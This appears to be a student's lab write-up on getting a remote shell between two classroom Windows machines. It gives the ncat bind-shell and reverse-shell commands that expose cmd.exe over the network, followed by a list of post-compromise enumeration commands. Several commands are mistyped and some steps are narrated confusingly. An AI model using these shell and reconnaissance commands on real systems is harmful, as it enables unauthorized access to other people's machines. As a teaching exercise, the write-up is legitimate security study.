# What is this assignment?
- In this assignment we are tasked on on obtaining a shell on our remote computer 
***

# What were the commands used? Part 1
- We start off this assignment by downloading nmap allowing our systems to ping each other 

- After this my teammate became Eve (attack) and I became Alice (victim). In the picture below I run the command `ncat -l 8001 -e cmd.exe -v` which switches my port to 8001. Then Eve runs the command `nact 10.0.16.138 8001` which allows access to my computer and all my files. During this a prompt is given saying " Microsoft Windows [Version 6.1.7601] Copyright (c) 2018Microsoft Corporation.  All rights reserved. " on Alice's command prompt. Then Alice runs the command `c:\Program Files\Nmap` giving access full access to my computer. Alice then runs `ipconfig\all` which dispalys the IP address of the windows system.

## Eve's POV
![image](https://user-images.githubusercontent.com/113852568/193849512-2bc7dcf8-6cba-44aa-8c21-0ca29eaa9522.png)
![image](https://user-images.githubusercontent.com/113852568/193851167-4a4b7b92-1c9a-4dfe-a312-36308887aeb3.png)

## Alice's POV
![image](https://user-images.githubusercontent.com/113852568/193847675-30e0cc34-471b-477c-9fd7-c7c12e41e96c.png)
***

# What were the commands used? Part 2
- We start this off with Eve running the command `ncat -l 8080 -vv` which allows for Alice to execute the command cmd.exe and push the command prompt over to Eve. Now I have access to Alice's command prompt as seen with the IP address being Alice's
![image](https://user-images.githubusercontent.com/113852568/193852531-af564119-d32f-4423-a391-09cba62014df.png)
![image](https://user-images.githubusercontent.com/113852568/193853256-05a6dd22-825b-44e0-8793-941645207029.png)

### Now we will be running some commands to get some data of Alice

- `net users`: This allows us to get the list of all local users

- `net view`: Enumerates the other hosts 

- `net user/DOMAIN`: Enumerates users on this domain

- `tasklist /svc`: Displays a list of services

- `arp -a`: Allows the user to enumerate the internal system without any special tools

- `tasklist/s IP_ADDRESS`: Displays information about the users IP address

- `vmic product get name, version, installlocation`: Displays the following information, name / version / install location

- `wmic process`: Displays running process details

- `wmic os`: Displays operating system details

- `wmic useraccount`: Displays user account details

- `systeminfo`: Shows detailed host information


***

# What went wrong?
- Nothing went wrong for me this time!